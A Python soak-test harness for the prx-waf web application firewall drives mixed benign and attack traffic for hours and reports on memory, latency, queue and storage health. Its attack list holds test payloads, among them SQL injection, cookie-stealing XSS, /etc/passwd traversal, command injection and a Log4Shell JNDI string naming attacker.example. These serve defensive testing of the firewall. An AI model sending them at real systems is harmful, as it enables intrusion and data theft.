#!/usr/bin/env python3
"""Long-run soak driver and sampler for prx-waf (C05).

Drives a steady mix of benign and attack requests at a WAF for a fixed
duration and samples, every interval:

* the WAF process: resident memory and open file descriptors (a local PID,
  or a container through podman/docker exec);
* client-side latency percentiles and outcomes per request class;
* /metrics: storage queue depth against capacity (B09), queue drops and
  storage write errors;
* the admin API's storage capacity report: database size and growth.

At the end it writes samples.csv, summary.json and report.md to --out and
exits 0 when every check passed, 1 when one failed, 2 on a usage error.

Standard library only, so it runs on any host with Python 3.9+. Started by
tests/soak/run.sh against a stack of its own, or directly against an
existing deployment:

    PRX_WAF_ADMIN_USER=admin PRX_WAF_ADMIN_PASSWORD=... \\
      tests/soak/soak.py drive --proxy http://10.0.0.5:80 --host-header shop.example \\
        --admin http://10.0.0.5:9527 --metrics http://10.0.0.5:9127/metrics \\
        --container prx-waf --duration 72h --rate 200 --out soak-72h

`soak.py origin --port N` serves the upstream run.sh puts behind the WAF.
"""

from __future__ import annotations

import argparse
import csv
import http.client
import json
import math
import os
import random
import re
import shutil
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# ── Traffic ──────────────────────────────────────────────────────────────────

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"

# (name, method, path, headers, body)
BENIGN = [
    ("home", "GET", "/", {}, None),
    ("listing", "GET", "/api/items?page={n}&sort=price", {}, None),
    ("search", "GET", "/search?q=blue+running+shoes+size+{n}", {}, None),
    ("asset", "GET", "/static/app.{n}.js", {}, None),
    ("login", "POST", "/api/login", {"Content-Type": "application/json"},
     '{{"username":"user{n}","password":"correct horse battery staple"}}'),
    ("order", "POST", "/api/orders", {"Content-Type": "application/json"},
     '{{"item":{n},"quantity":2,"note":"leave at the door, thanks"}}'),
    ("head", "HEAD", "/health", {}, None),
]

ATTACKS = [
    ("sqli", "GET", "/api/items?id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--", {}, None),
    ("xss", "GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E", {}, None),
    ("traversal", "GET", "/static/..%2F..%2F..%2F..%2Fetc%2Fpasswd", {}, None),
    ("rce", "POST", "/api/orders", {"Content-Type": "application/x-www-form-urlencoded"},
     "note=%3Bcat%20%2Fetc%2Fpasswd%3B&item={n}"),
    ("scanner", "GET", "/wp-admin/install.php", {"User-Agent": "sqlmap/1.7.2#stable (https://sqlmap.org)"}, None),
    ("log4shell", "GET", "/", {"X-Api-Version": "${jndi:ldap://attacker.example/a}"}, None),
]


class Histogram:
    """Log-bucketed latency histogram: bounded memory for any duration."""

    BASE_MS = 0.05
    FACTOR = 1.08
    SIZE = 200  # up to ~0.05 ms * 1.08^200, about 240 s

    def __init__(self) -> None:
        self.counts = [0] * (self.SIZE + 1)
        self.n = 0

    def add(self, ms: float) -> None:
        if ms <= self.BASE_MS:
            i = 0
        else:
            i = min(self.SIZE, int(math.log(ms / self.BASE_MS, self.FACTOR)) + 1)
        self.counts[i] += 1
        self.n += 1

    def merge(self, other: "Histogram") -> None:
        for i, c in enumerate(other.counts):
            self.counts[i] += c
        self.n += other.n

    def quantile(self, q: float) -> float | None:
        if self.n == 0:
            return None
        want = q * self.n
        seen = 0
        for i, c in enumerate(self.counts):
            seen += c
            if seen >= want and c:
                return self.BASE_MS * self.FACTOR ** i
        return self.BASE_MS * self.FACTOR ** self.SIZE


class Window:
    """What the traffic threads saw since the last sample."""

    def __init__(self) -> None:
        self.latency = Histogram()
        self.counts: dict[str, int] = {}

    def count(self, key: str) -> None:
        self.counts[key] = self.counts.get(key, 0) + 1


class Traffic:
    def __init__(self, proxy: str, host_header: str | None, rate: float, attack_percent: float,
                 workers: int, timeout: float) -> None:
        url = urllib.parse.urlsplit(proxy)
        if url.scheme not in ("http", "https") or not url.hostname:
            raise SystemExit(f"--proxy must be http(s)://host[:port], got {proxy!r}")
        self.scheme = url.scheme
        self.address = (url.hostname, url.port or (443 if url.scheme == "https" else 80))
        self.host_header = host_header or url.netloc
        self.rate = rate
        self.attack_percent = attack_percent
        self.workers = workers
        self.timeout = timeout
        self.lock = threading.Lock()
        self.window = Window()
        self.total = Window()
        self.stop = threading.Event()

    def take_window(self) -> Window:
        with self.lock:
            window, self.window = self.window, Window()
            self.total.latency.merge(window.latency)
            for k, v in window.counts.items():
                self.total.counts[k] = self.total.counts.get(k, 0) + v
        return window

    def connect(self) -> http.client.HTTPConnection:
        if self.scheme == "https":
            import ssl  # noqa: PLC0415 - only for https targets
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            return http.client.HTTPSConnection(*self.address, timeout=self.timeout, context=context)
        return http.client.HTTPConnection(*self.address, timeout=self.timeout)

    def run_worker(self, seed: int) -> None:
        rng = random.Random(seed)
        interval = self.workers / self.rate if self.rate > 0 else 0.0
        conn = self.connect()
        next_at = time.monotonic() + rng.random() * interval
        while not self.stop.is_set():
            if interval:
                delay = next_at - time.monotonic()
                if delay > 0:
                    self.stop.wait(delay)
                    if self.stop.is_set():
                        break
                next_at += interval
            attack = rng.random() * 100 < self.attack_percent
            name, method, path, headers, body = rng.choice(ATTACKS if attack else BENIGN)
            n = rng.randint(1, 10_000)
            all_headers = {"Host": self.host_header, "User-Agent": UA, **headers}
            data = body.format(n=n).encode() if body else None
            klass = "attack" if attack else "benign"
            started = time.perf_counter()
            try:
                conn.request(method, path.format(n=n), body=data, headers=all_headers)
                response = conn.getresponse()
                response.read()
                status = response.status
                if response.getheader("Connection", "").lower() == "close":
                    conn.close()
                    conn = self.connect()
            except (OSError, http.client.HTTPException):
                status = 0
                conn.close()
                conn = self.connect()
            ms = (time.perf_counter() - started) * 1000
            if status == 0:
                outcome = "error"
            elif attack:
                outcome = "blocked" if status == 403 else "passed"
            else:
                outcome = "ok" if status < 400 or status == 404 else "refused"
            with self.lock:
                self.window.latency.add(ms)
                self.window.count(f"{klass}.{outcome}")
                self.window.count(f"{klass}.{name}.{outcome}")
        conn.close()


# ── Sampling ─────────────────────────────────────────────────────────────────

METRIC = re.compile(r'^([a-zA-Z_:][a-zA-Z0-9_:]*)(\{[^}]*\})?\s+([-+0-9.eEinfNa]+)')
LABEL = re.compile(r'(\w+)="((?:[^"\\]|\\.)*)"')


def parse_metrics(text: str) -> dict[str, list[tuple[dict[str, str], float]]]:
    out: dict[str, list[tuple[dict[str, str], float]]] = {}
    for line in text.splitlines():
        if not line or line.startswith("#"):
            continue
        m = METRIC.match(line)
        if not m:
            continue
        labels = dict(LABEL.findall(m.group(2) or ""))
        try:
            value = float(m.group(3))
        except ValueError:
            continue
        out.setdefault(m.group(1), []).append((labels, value))
    return out


def storage_figures(metrics: dict) -> dict[str, float | None]:
    depth = {l.get("queue"): v for l, v in metrics.get("prxwaf_queue_depth", [])}
    capacity = {l.get("queue"): v for l, v in metrics.get("prxwaf_queue_capacity", [])}
    fill = [depth[q] / capacity[q] for q in depth if capacity.get(q)]
    drops = sum(v for l, v in metrics.get("prxwaf_budget_events_total", []) if l.get("subsystem") == "queue")
    write_errors = sum(v for l, v in metrics.get("prxwaf_storage_write_rows_total", []) if l.get("result") == "error")
    rows_ok = sum(v for l, v in metrics.get("prxwaf_storage_write_rows_total", []) if l.get("result") == "ok")
    return {
        "queue_fill_max": max(fill) if fill else None,
        "queue_depth_total": sum(depth.values()) if depth else None,
        "queue_drops_total": drops if metrics else None,
        "storage_write_errors_total": write_errors if metrics else None,
        "storage_rows_written_total": rows_ok if metrics else None,
    }


class Process:
    """Resident memory (KiB) and open descriptors of the WAF."""

    def __init__(self, pid: int | None, container: str | None, runtime: str) -> None:
        self.pid, self.container, self.runtime = pid, container, runtime

    def sample(self) -> tuple[int | None, int | None]:
        if self.container:
            return self._container()
        if self.pid:
            return self._local()
        return None, None

    def _container(self) -> tuple[int | None, int | None]:
        script = "grep VmRSS /proc/1/status; ls /proc/1/fd | wc -l"
        try:
            out = subprocess.run([self.runtime, "exec", self.container, "sh", "-c", script],
                                 capture_output=True, text=True, timeout=20, check=False).stdout
        except (OSError, subprocess.TimeoutExpired):
            return None, None
        rss = re.search(r"VmRSS:\s+(\d+)", out)
        fds = re.findall(r"^\s*(\d+)\s*$", out, re.M)
        return (int(rss.group(1)) if rss else None, int(fds[-1]) if fds else None)

    def _local(self) -> tuple[int | None, int | None]:
        status = f"/proc/{self.pid}/status"
        if os.path.exists(status):
            rss = None
            with open(status, encoding="utf-8") as f:
                for line in f:
                    if line.startswith("VmRSS:"):
                        rss = int(line.split()[1])
            try:
                fds = len(os.listdir(f"/proc/{self.pid}/fd"))
            except OSError:
                fds = None
            return rss, fds
        # macOS and other systems without /proc.
        try:
            rss_out = subprocess.run(["ps", "-o", "rss=", "-p", str(self.pid)], capture_output=True,
                                     text=True, timeout=10, check=False).stdout.strip()
            rss = int(rss_out) if rss_out.isdigit() else None
        except (OSError, subprocess.TimeoutExpired):
            rss = None
        fds = None
        if shutil.which("lsof"):
            try:
                out = subprocess.run(["lsof", "-n", "-P", "-p", str(self.pid)], capture_output=True,
                                     text=True, timeout=30, check=False).stdout
                fds = sum(1 for line in out.splitlines()[1:] if re.search(r"\s\d+[urw]\s", line))
            except (OSError, subprocess.TimeoutExpired):
                fds = None
        return rss, fds


class Admin:
    """The admin API, for the storage capacity report (database size)."""

    def __init__(self, url: str | None) -> None:
        self.url = url.rstrip("/") if url else None
        self.token = os.environ.get("PRX_WAF_ADMIN_TOKEN") or None

    def _login(self) -> None:
        user = os.environ.get("PRX_WAF_ADMIN_USER")
        password = os.environ.get("PRX_WAF_ADMIN_PASSWORD")
        if not (self.url and user and password):
            return
        body = json.dumps({"username": user, "password": password}).encode()
        req = urllib.request.Request(f"{self.url}/api/auth/login", data=body,
                                     headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as r:  # noqa: S310 - operator-given URL
            self.token = json.load(r)["data"]["access_token"]

    def capacity(self) -> dict | None:
        if not self.url:
            return None
        for attempt in range(2):
            try:
                if not self.token:
                    self._login()
                if not self.token:
                    return None
                req = urllib.request.Request(f"{self.url}/api/system/storage/capacity",
                                             headers={"Authorization": f"Bearer {self.token}"})
                with urllib.request.urlopen(req, timeout=30) as r:  # noqa: S310
                    return json.load(r).get("data")
            except urllib.error.HTTPError as e:
                if e.code == 401 and attempt == 0 and os.environ.get("PRX_WAF_ADMIN_USER"):
                    self.token = None
                    continue
                return None
            except (OSError, ValueError, KeyError):
                return None
        return None


def fetch(url: str | None) -> str | None:
    if not url:
        return None
    try:
        with urllib.request.urlopen(url, timeout=15) as r:  # noqa: S310 - operator-given URL
            return r.read().decode("utf-8", "replace")
    except (OSError, ValueError):
        return None


# ── Verdicts ─────────────────────────────────────────────────────────────────

def slope_per_hour(points: list[tuple[float, float]]) -> float | None:
    """Least-squares slope of (seconds, value), per hour."""
    if len(points) < 3:
        return None
    n = len(points)
    mx = sum(p[0] for p in points) / n
    my = sum(p[1] for p in points) / n
    den = sum((p[0] - mx) ** 2 for p in points)
    if den == 0:
        return None
    return sum((p[0] - mx) * (p[1] - my) for p in points) / den * 3600


def verdicts(rows: list[dict], total: Window, duration: float, limits: argparse.Namespace) -> list[dict]:
    checks = []

    def check(name: str, ok: bool | None, value: str, rule: str, result: str | None = None) -> None:
        checks.append({"check": name,
                       "result": result or ("skip" if ok is None else ("pass" if ok else "fail")),
                       "value": value, "rule": rule})

    # Judge the second half: the first is warm-up (caches, pools, queues).
    half = [r for r in rows if r["elapsed_s"] >= duration / 2]
    rss = [(r["elapsed_s"], r["rss_kib"] / 1024) for r in half if r["rss_kib"] is not None]
    if rss:
        mean = sum(v for _, v in rss) / len(rss)
        slope = slope_per_hour(rss)
        growth = (slope or 0) / mean * 100 if mean else 0
        window_h = (rss[-1][0] - rss[0][0]) / 3600
        value = f"{mean:.0f} MiB mean, {slope or 0:+.2f} MiB/h ({growth:+.2f} %/h) over {window_h:.2f} h"
        rule = f"RSS slope over the second half <= {limits.rss_growth_pct_per_hour} % of its mean per hour"
        if window_h < limits.rss_min_hours:
            # Minutes of samples measure allocator and cache warm-up, not a
            # leak: a per-hour slope extrapolated from them says nothing.
            check("memory", None, value,
                  f"{rule}; judged only when the second half spans >= {limits.rss_min_hours} h",
                  result="info")
        else:
            check("memory", growth <= limits.rss_growth_pct_per_hour, value, rule)
    else:
        check("memory", None, "no RSS samples", "needs --pid or --container")
    fds = [r["fds"] for r in half if r["fds"] is not None]
    if fds:
        check("file descriptors", max(fds) - min(fds) <= limits.fd_spread,
              f"{min(fds)}..{max(fds)}", f"spread over the second half <= {limits.fd_spread}")
    else:
        check("file descriptors", None, "no FD samples", "needs --pid or --container")

    counts = total.counts
    benign = sum(v for k, v in counts.items() if k.startswith("benign.") and k.count(".") == 1)
    attacks = sum(v for k, v in counts.items() if k.startswith("attack.") and k.count(".") == 1)
    errors = counts.get("benign.error", 0) + counts.get("attack.error", 0)
    sent = benign + attacks
    check("transport errors", sent > 0 and errors / sent * 100 <= limits.error_pct,
          f"{errors} of {sent} ({errors / sent * 100 if sent else 0:.3f} %)",
          f"connection errors and timeouts <= {limits.error_pct} %")
    refused = counts.get("benign.refused", 0) + counts.get("benign.404", 0)
    check("benign refused", benign > 0 and refused / benign * 100 <= limits.false_positive_pct,
          f"{refused} of {benign}", f"benign requests answered 4xx/5xx (including 404) <= {limits.false_positive_pct} %")
    blocked = counts.get("attack.blocked", 0)
    check("attacks blocked", attacks > 0 and blocked / attacks * 100 >= limits.block_pct,
          f"{blocked} of {attacks}", f"attack requests answered 403 >= {limits.block_pct} %")

    p99_all = total.latency.quantile(0.99)
    check("latency p99", p99_all is not None and p99_all <= limits.p99_ms,
          f"{p99_all or 0:.1f} ms (p50 {total.latency.quantile(0.5) or 0:.1f}, p95 {total.latency.quantile(0.95) or 0:.1f})",
          f"p99 over the run <= {limits.p99_ms} ms")
    quarter = max(1, len(rows) // 4)
    early = [r["p99_ms"] for r in rows[quarter:2 * quarter] if r["p99_ms"] is not None]
    late = [r["p99_ms"] for r in rows[-quarter:] if r["p99_ms"] is not None]
    if early and late:
        e, l = sorted(early)[len(early) // 2], sorted(late)[len(late) // 2]
        check("latency drift", l <= max(e * limits.p99_drift, e + 5),
              f"median interval p99 {e:.1f} ms (2nd quarter) -> {l:.1f} ms (last quarter)",
              f"last quarter <= {limits.p99_drift}x the second quarter (or +5 ms)")

    # Detect counter resets (process restart masking drops/errors) and scrape gaps.
    counter_resets = detect_counter_resets(rows)
    check("counter monotonicity", counter_resets == 0,
          f"{counter_resets} counter reset(s)",
          "monotonic counters must never decrease mid-run")
    scrape_gaps = detect_scrape_gaps(rows)
    check("scrape continuity", scrape_gaps == 0,
          f"{scrape_gaps} scrape gap(s)",
          "no scrape gap exceeding 2.5x median sample interval")

    drops = [r["queue_drops_total"] for r in rows if r["queue_drops_total"] is not None]
    if drops:
        drop_delta = monotonic_delta(drops)
        check("queue drops", drop_delta <= 0, f"{drop_delta:.0f} during the run",
              "no storage queue drops (prxwaf_budget_events_total{subsystem=\"queue\"})")
    else:
        check("queue drops", None, "no /metrics", "needs --metrics")
    werr = [r["storage_write_errors_total"] for r in rows if r["storage_write_errors_total"] is not None]
    if werr:
        werr_delta = monotonic_delta(werr)
        check("storage write errors", werr_delta <= 0, f"{werr_delta:.0f} during the run",
              "no failed storage writes")
    else:
        check("storage write errors", None, "no /metrics", "needs --metrics")
    fill = [r["queue_fill_max"] for r in rows if r["queue_fill_max"] is not None]
    if fill:
        check("queue backlog", max(fill) < limits.queue_fill, f"max fill {max(fill) * 100:.1f} %",
              f"no queue above {limits.queue_fill * 100:.0f} % of its capacity")
    else:
        check("queue backlog", None, "no /metrics", "needs --metrics")
    # Per-metric telemetry coverage & max consecutive missing intervals.
    if rows:
        required_metrics = (
            "rss_kib",
            "fds",
            "queue_drops_total",
            "storage_write_errors_total",
            "queue_fill_max",
            "db_bytes",
        )
        worst_cov = 1.0
        worst_streak = 0
        worst_metric = ""
        for key in required_metrics:
            present = sum(1 for r in rows if r.get(key) is not None)
            cov = present / len(rows)
            streak = 0
            max_streak = 0
            for r in rows:
                if r.get(key) is None:
                    streak += 1
                    if streak > max_streak:
                        max_streak = streak
                else:
                    streak = 0
            if cov < worst_cov or max_streak > worst_streak:
                if cov < worst_cov or (cov == worst_cov and max_streak > worst_streak):
                    worst_metric = key
                worst_cov = min(worst_cov, cov)
                worst_streak = max(worst_streak, max_streak)
        check(
            "telemetry coverage",
            worst_cov >= 0.99 and worst_streak <= 2,
            f"min coverage {worst_cov * 100:.1f} %, max consecutive missing {worst_streak} ({worst_metric or 'all'})",
            "every telemetry metric coverage >= 99 % and consecutive missing <= 2 intervals",
        )
        target_rate = float(getattr(limits, "rate", 0.0) or 0.0)
        actual_rps = sent / max(duration, 1.0)
        if target_rate > 0:
            check(
                "throughput",
                actual_rps >= target_rate * 0.95,
                f"{actual_rps:.2f} req/s actual vs {target_rate:.2f} req/s target",
                "steady-state average throughput >= 95 % of target rate",
            )
        sample_secs = int(getattr(limits, "sample_secs", 60) or 60)
        min_samples = max(3, int(duration / max(sample_secs, 1) * 0.95))
        if duration >= FULL_SOAK_MIN_DURATION_S:
            min_samples = max(min_samples, 10)
        check(
            "sampling density",
            len(rows) >= min_samples and sample_secs <= 300,
            f"{len(rows)} samples at {sample_secs}s interval (need >= {min_samples} and interval <= 300s)",
            "continuous sampling density sufficient to observe trends",
        )

    db = [(r["elapsed_s"], r["db_bytes"]) for r in rows if r["db_bytes"] is not None]
    if len(db) >= 2:
        per_hour = (db[-1][1] - db[0][1]) / max(1.0, db[-1][0] - db[0][0]) * 3600
        projected = (db[-1][1] + per_hour * max(0.0, 72 - db[-1][0] / 3600)) / 2 ** 30
        val_str = (
            f"{db[-1][1] / 2 ** 20:.1f} MiB, {per_hour / 2 ** 20:+.1f} MiB/h, "
            f"{projected:.2f} GiB at 72 h"
        )
        if limits.db_max_gib == 0:
            check("database growth", None, val_str, "reported only (--db-max-gib 0)", result="info")
        else:
            check(
                "database growth",
                db[-1][1] + per_hour * (72 - db[-1][0] / 3600) <= limits.db_max_gib * 2 ** 30,
                val_str,
                f"projected size at 72 h <= {limits.db_max_gib} GiB",
            )
    else:
        check("database growth", None, "no capacity report", "needs --admin and credentials")
    return checks


def monotonic_delta(values: list[float]) -> float:
    """Sum positive increments across samples so a counter reset never hides losses."""
    total = 0.0
    for prev, cur in zip(values, values[1:]):
        if cur >= prev:
            total += cur - prev
        else:
            # Counter restarted mid-run; add post-restart value rather than subtracting.
            total += cur
    return total


def detect_counter_resets(rows: list[dict]) -> int:
    resets = 0
    for key in ("queue_drops_total", "storage_write_errors_total"):
        vals = [r[key] for r in rows if r.get(key) is not None]
        for prev, cur in zip(vals, vals[1:]):
            if cur < prev:
                resets += 1
    return resets


def detect_scrape_gaps(rows: list[dict], factor: float = 2.5) -> int:
    times = [float(r["elapsed_s"]) for r in rows if r.get("elapsed_s") is not None]
    if len(times) < 3:
        return 0
    deltas = [b - a for a, b in zip(times, times[1:]) if b > a]
    if not deltas:
        return 0
    med = sorted(deltas)[len(deltas) // 2]
    threshold = max(med * factor, med + 5.0)
    return sum(1 for d in deltas if d > threshold)


FULL_SOAK_MIN_DURATION_S = 24 * 3600


def classify_run(
    rows: list[dict],
    checks: list[dict],
    actual_duration_s: float,
    target_duration_s: float,
    interrupted: bool = False,
    short_mode: bool = False,
) -> dict:
    """Explicitly separate full_run / short_smoke / interrupted / no_data."""
    if not rows:
        return {"classification": "no_data", "full_soak_verdict": "NOT_EXECUTED", "failed_checks": ["no_data"]}
    failed = [c["check"] for c in checks if c.get("result") == "fail"]
    skipped = [c["check"] for c in checks if c.get("result") == "skip"]
    if interrupted or actual_duration_s < target_duration_s * 0.95:
        return {
            "classification": "interrupted" if interrupted else "short_smoke",
            "full_soak_verdict": "NOT_EXECUTED" if short_mode else "FAILED",
            "failed_checks": failed + [f"missing_telemetry:{s}" for s in skipped] + ["duration_below_target"],
        }
    if short_mode:
        return {
            "classification": "short_smoke",
            "full_soak_verdict": "NOT_EXECUTED",
            "failed_checks": failed + [f"missing_telemetry:{s}" for s in skipped],
        }
    all_failures = failed + [f"missing_telemetry:{s}" for s in skipped]
    return {
        "classification": "full_run",
        "full_soak_verdict": "PASS" if not all_failures else "FAILED",
        "failed_checks": all_failures,
    }


def write_report(out: str, args: argparse.Namespace, rows: list[dict], checks: list[dict],
                 total: Window, started: float, ended: float,
                 run_classification: dict | None = None) -> dict:
    actual_duration_s = round(ended - started, 1)
    if run_classification is None:
        short_flag = bool(getattr(args, "short", False)) or args.duration < FULL_SOAK_MIN_DURATION_S
        target_s = max(float(args.duration), float(FULL_SOAK_MIN_DURATION_S))
        run_classification = classify_run(
            rows, checks, actual_duration_s, target_s,
            interrupted=False, short_mode=short_flag,
        )
    passed = run_classification["full_soak_verdict"] == "PASS"
    summary = {
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(started)),
        "ended": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(ended)),
        "duration_s": actual_duration_s,
        "planned_s": args.duration,
        "rate_rps": args.rate,
        "attack_percent": args.attack_percent,
        "requests": total.counts,
        "latency_ms": {q: total.latency.quantile(v) for q, v in
                       (("p50", 0.5), ("p95", 0.95), ("p99", 0.99), ("p999", 0.999))},
        "checks": checks,
        "classification": run_classification["classification"],
        "full_soak_verdict": run_classification["full_soak_verdict"],
        "failed_checks": run_classification["failed_checks"],
        "passed": passed,
    }
    with open(os.path.join(out, "summary.json"), "w", encoding="utf-8") as f:
        json.dump(summary, f, indent=2)
    lines = [
        "# prx-waf soak report",
        "",
        f"- window: {summary['started']} .. {summary['ended']} ({summary['duration_s'] / 3600:.2f} h of "
        f"{args.duration / 3600:.2f} h planned)",
        f"- classification: **{summary['classification']}** (full_soak_verdict: **{summary['full_soak_verdict']}**)",
        f"- traffic: {args.rate} req/s target, {args.attack_percent} % attacks, {args.workers} connections, "
        f"target {args.proxy} (Host: {args.host_header or '-'})",
        f"- requests: {sum(v for k, v in total.counts.items() if k.count('.') == 1)}, "
        f"samples: {len(rows)} every {args.sample_secs} s",
        f"- result: **{'PASS' if summary['passed'] else summary['full_soak_verdict']}**",
        "",
        "| check | result | value | rule |",
        "|---|---|---|---|",
    ]
    lines += [f"| {c['check']} | {c['result']} | {c['value']} | {c['rule']} |" for c in checks]
    lines += ["", "## Requests by class", "", "| class | outcome | count |", "|---|---|---|"]
    for key in sorted(k for k in total.counts if k.count(".") == 2):
        klass, name, outcome = key.split(".")
        lines.append(f"| {klass} {name} | {outcome} | {total.counts[key]} |")
    lines += ["", "Samples: `samples.csv` (one row per interval). Summary: `summary.json`.", ""]
    with open(os.path.join(out, "report.md"), "w", encoding="utf-8") as f:
        f.write("\n".join(lines))
    return summary


FIELDS = ["time", "elapsed_s", "rss_kib", "fds", "requests", "errors", "rps", "p50_ms", "p95_ms", "p99_ms",
          "queue_fill_max", "queue_depth_total", "queue_drops_total", "storage_write_errors_total",
          "storage_rows_written_total", "db_bytes", "events_per_second"]


def duration_secs(text: str) -> int:
    m = re.fullmatch(r"(\d+)([smhd]?)", text.strip())
    if not m:
        raise argparse.ArgumentTypeError(f"duration like 600, 10m, 72h or 3d, got {text!r}")
    return int(m.group(1)) * {"": 1, "s": 1, "m": 60, "h": 3600, "d": 86400}[m.group(2)]


def drive(args: argparse.Namespace) -> int:
    os.makedirs(args.out, exist_ok=True)
    traffic = Traffic(args.proxy, args.host_header, args.rate, args.attack_percent, args.workers, args.timeout)
    process = Process(args.pid, args.container, args.runtime)
    admin = Admin(args.admin)
    threads = [threading.Thread(target=traffic.run_worker, args=(i,), daemon=True) for i in range(args.workers)]
    started = time.time()
    t0 = time.monotonic()
    for t in threads:
        t.start()
    rows: list[dict] = []
    csv_file = open(os.path.join(args.out, "samples.csv"), "w", newline="", encoding="utf-8")  # noqa: SIM115
    writer = csv.DictWriter(csv_file, fieldnames=FIELDS)
    writer.writeheader()
    print(f"soak: {args.duration} s at {args.rate} req/s ({args.attack_percent} % attacks) -> {args.out}",
          flush=True)
    next_sample = t0 + args.sample_secs
    interrupted = False
    try:
        while True:
            now = time.monotonic()
            end = t0 + args.duration
            time.sleep(max(0.0, min(next_sample, end) - now))
            now = time.monotonic()
            window = traffic.take_window()
            rss, fds = process.sample()
            metrics = parse_metrics(fetch(args.metrics) or "") if args.metrics else {}
            figures = storage_figures(metrics)
            capacity = admin.capacity()
            n = sum(v for k, v in window.counts.items() if k.count(".") == 1)
            row = {
                "time": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                "elapsed_s": round(now - t0, 1),
                "rss_kib": rss,
                "fds": fds,
                "requests": n,
                "errors": window.counts.get("benign.error", 0) + window.counts.get("attack.error", 0),
                "rps": round(n / args.sample_secs, 1),
                "p50_ms": window.latency.quantile(0.5),
                "p95_ms": window.latency.quantile(0.95),
                "p99_ms": window.latency.quantile(0.99),
                **figures,
                "db_bytes": capacity.get("database_bytes") if capacity else None,
                "events_per_second": capacity.get("events_per_second") if capacity else None,
            }
            rows.append(row)
            writer.writerow(row)
            csv_file.flush()
            print(f"  {row['elapsed_s']:>8.0f}s rss={rss} fds={fds} rps={row['rps']} "
                  f"p99={row['p99_ms'] and round(row['p99_ms'], 1)}ms drops={row['queue_drops_total']} "
                  f"db={row['db_bytes']}", flush=True)
            if now >= end:
                break
            next_sample += args.sample_secs
    except KeyboardInterrupt:
        interrupted = True
        print("soak: interrupted; reporting what was measured", flush=True)
    finally:
        traffic.stop.set()
        for t in threads:
            t.join(timeout=args.timeout + 1)
        csv_file.close()
    traffic.take_window()
    ended = time.time()
    actual_duration_s = min(args.duration, time.monotonic() - t0)
    checks = verdicts(rows, traffic.total, actual_duration_s, args)
    short_mode = bool(getattr(args, "short", False)) or args.duration < FULL_SOAK_MIN_DURATION_S
    target_duration_s = max(float(args.duration), float(FULL_SOAK_MIN_DURATION_S))
    run_classification = classify_run(
        rows,
        checks,
        actual_duration_s,
        target_duration_s,
        interrupted=interrupted,
        short_mode=short_mode,
    )
    summary = write_report(
        args.out, args, rows, checks, traffic.total, started, ended,
        run_classification=run_classification,
    )
    with open(os.path.join(args.out, "report.md"), encoding="utf-8") as f:
        print(f.read())
    if interrupted:
        return 1
    return 0 if summary["passed"] else 1


# ── Origin ───────────────────────────────────────────────────────────────────

class OriginHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _answer(self) -> None:
        length = int(self.headers.get("Content-Length") or 0)
        if length:
            self.rfile.read(length)
        body = b"" if self.command == "HEAD" else json.dumps({"ok": True, "path": self.path}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_GET = do_POST = do_PUT = do_DELETE = do_HEAD = _answer  # noqa: N815

    def log_message(self, *_: object) -> None:  # quiet
        return


def origin(args: argparse.Namespace) -> int:
    server = ThreadingHTTPServer((args.bind, args.port), OriginHandler)
    server.daemon_threads = True
    print(f"origin: listening on {args.bind}:{args.port}", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = parser.add_subparsers(dest="command", required=True)
    d = sub.add_parser("drive", help="drive traffic, sample, report")
    d.add_argument("--proxy", required=True, help="http(s)://host:port of the WAF's proxy listener")
    d.add_argument("--host-header", help="Host header of the protected site (default: the --proxy authority)")
    d.add_argument("--duration", type=duration_secs, default=72 * 3600, help="600, 10m, 72h (default 72h)")
    d.add_argument("--rate", type=float, default=50.0, help="requests per second (default 50)")
    d.add_argument("--attack-percent", type=float, default=10.0, help="share of attack requests (default 10)")
    d.add_argument("--workers", type=int, default=8, help="parallel keep-alive connections (default 8)")
    d.add_argument("--timeout", type=float, default=10.0, help="per-request timeout, seconds")
    d.add_argument("--sample-secs", type=int, default=60, help="sampling interval, seconds (default 60)")
    d.add_argument("--metrics", help="the WAF's /metrics URL")
    d.add_argument("--admin", help="the admin API origin, for the storage capacity report")
    d.add_argument("--pid", type=int, help="PID of a local WAF process")
    d.add_argument("--container", help="container name of the WAF (RSS and FDs read through exec)")
    d.add_argument("--runtime", default=shutil.which("podman") and "podman" or "docker")
    d.add_argument("--out", required=True, help="directory for samples.csv, summary.json, report.md")
    d.add_argument("--rss-growth-pct-per-hour", type=float, default=1.0)
    d.add_argument("--rss-min-hours", type=float, default=1.0,
                   help="judge the memory slope only when the judged window spans this long (default 1 h); "
                        "shorter, it is reported as info")
    d.add_argument("--fd-spread", type=int, default=64)
    d.add_argument("--error-pct", type=float, default=0.1)
    d.add_argument("--false-positive-pct", type=float, default=0.5)
    d.add_argument("--block-pct", type=float, default=95.0)
    d.add_argument("--p99-ms", type=float, default=250.0)
    d.add_argument("--p99-drift", type=float, default=2.0)
    d.add_argument("--queue-fill", type=float, default=0.8)
    d.add_argument("--db-max-gib", type=float, default=0.0, help="fail when the 72 h projection exceeds it")
    d.add_argument("--short", action="store_true",
                   help="mark run as a short smoke test; never yields a full soak PASS verdict")
    o = sub.add_parser("origin", help="serve a 200-for-everything upstream")
    o.add_argument("--bind", default="127.0.0.1")
    o.add_argument("--port", type=int, required=True)
    args = parser.parse_args()
    if args.command == "origin":
        return origin(args)
    if args.rate <= 0 or args.workers <= 0 or args.sample_secs <= 0:
        parser.error("--rate, --workers and --sample-secs must be positive")
    return drive(args)


if __name__ == "__main__":
    sys.exit(main())
